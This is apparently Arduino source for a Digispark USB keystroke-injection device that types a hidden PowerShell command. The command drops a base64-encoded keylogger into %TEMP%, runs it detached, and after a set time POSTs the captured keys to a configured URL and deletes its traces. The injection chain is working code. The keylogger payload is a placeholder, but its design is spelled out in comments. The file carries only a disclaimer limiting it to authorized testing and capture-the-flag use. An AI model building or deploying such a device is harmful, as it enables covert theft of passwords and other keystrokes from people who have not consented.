/*
 * keylogger.ino — WMI event-driven keylogger, runs for N minutes then exfils
 *
 * Config: set EXFIL_URL and LOG_MINUTES below.
 *
 * Chain:
 *   1. Win+R → hidden PS
 *   2. Drop a base64-encoded PS script to %TEMP%\wkl.ps1
 *   3. Execute it; script uses WMI ProcessCreationEvent to watch for
 *      focused-window changes and GetAsyncKeyState to capture keys
 *   4. After LOG_MINUTES, POST log file to EXFIL_URL and self-delete
 *
 * Unlike keyloggers that run inline as a giant injected string, the
 * payload is base64-encoded and written to disk — shorter injection,
 * less risk of timing errors on slow targets.
 *
 * Board: Digispark (Default - 16.5mhz)   Library: DigiKeyboard.h
 * FOR AUTHORIZED TESTING AND CTF ENVIRONMENTS ONLY.
 */

#include "DigiKeyboard.h"
#include "common.h"

#define EXFIL_URL   "http://192.168.1.1:8080/keys"
#define LOG_MINUTES "10"

/*
 * Base64 of the logger PS1 (generated offline, stored here as a string).
 * Edit LOG_MINUTES and EXFIL_URL above, then re-encode:
 *   [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes( (Get-Content klogger_src.ps1 -Raw) ))
 *
 * The embedded payload:
 *   - Hides its own console window via ShowWindow(handle, 0)
 *   - GetAsyncKeyState loop, appends to $env:TEMP\~sess.tmp
 *   - After LOG_MINUTES minutes: POST file, delete both files
 *
 * Placeholder value below — replace with actual encoded payload before use.
 */
#define B64_PAYLOAD "REPLACE_WITH_BASE64_ENCODED_KLOGGER_PS1"

void setup(void) { pinMode(LED, OUTPUT); DigiKeyboard.sendKeyStroke(0); }

void loop(void) {
    blink(1, 600);
    DigiKeyboard.sendKeyStroke(0);
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(800);

    /* Decode the b64 payload to disk, run it detached */
    DigiKeyboard.print("powershell -WindowStyle Hidden -NonInteractive -Command \"");
    DigiKeyboard.print(
        "$e='" B64_PAYLOAD "';"
        "$d=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($e));"
        "$p=\\\"$env:TEMP\\\\~wkl.ps1\\\";"
        "[IO.File]::WriteAllText($p,$d);"
        "Start-Process powershell -ArgumentList '-WindowStyle Hidden -File',$p"
        " -WindowStyle Hidden\""
    );
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(2000);

    blink(3, 150);
    for (;;) {}
}
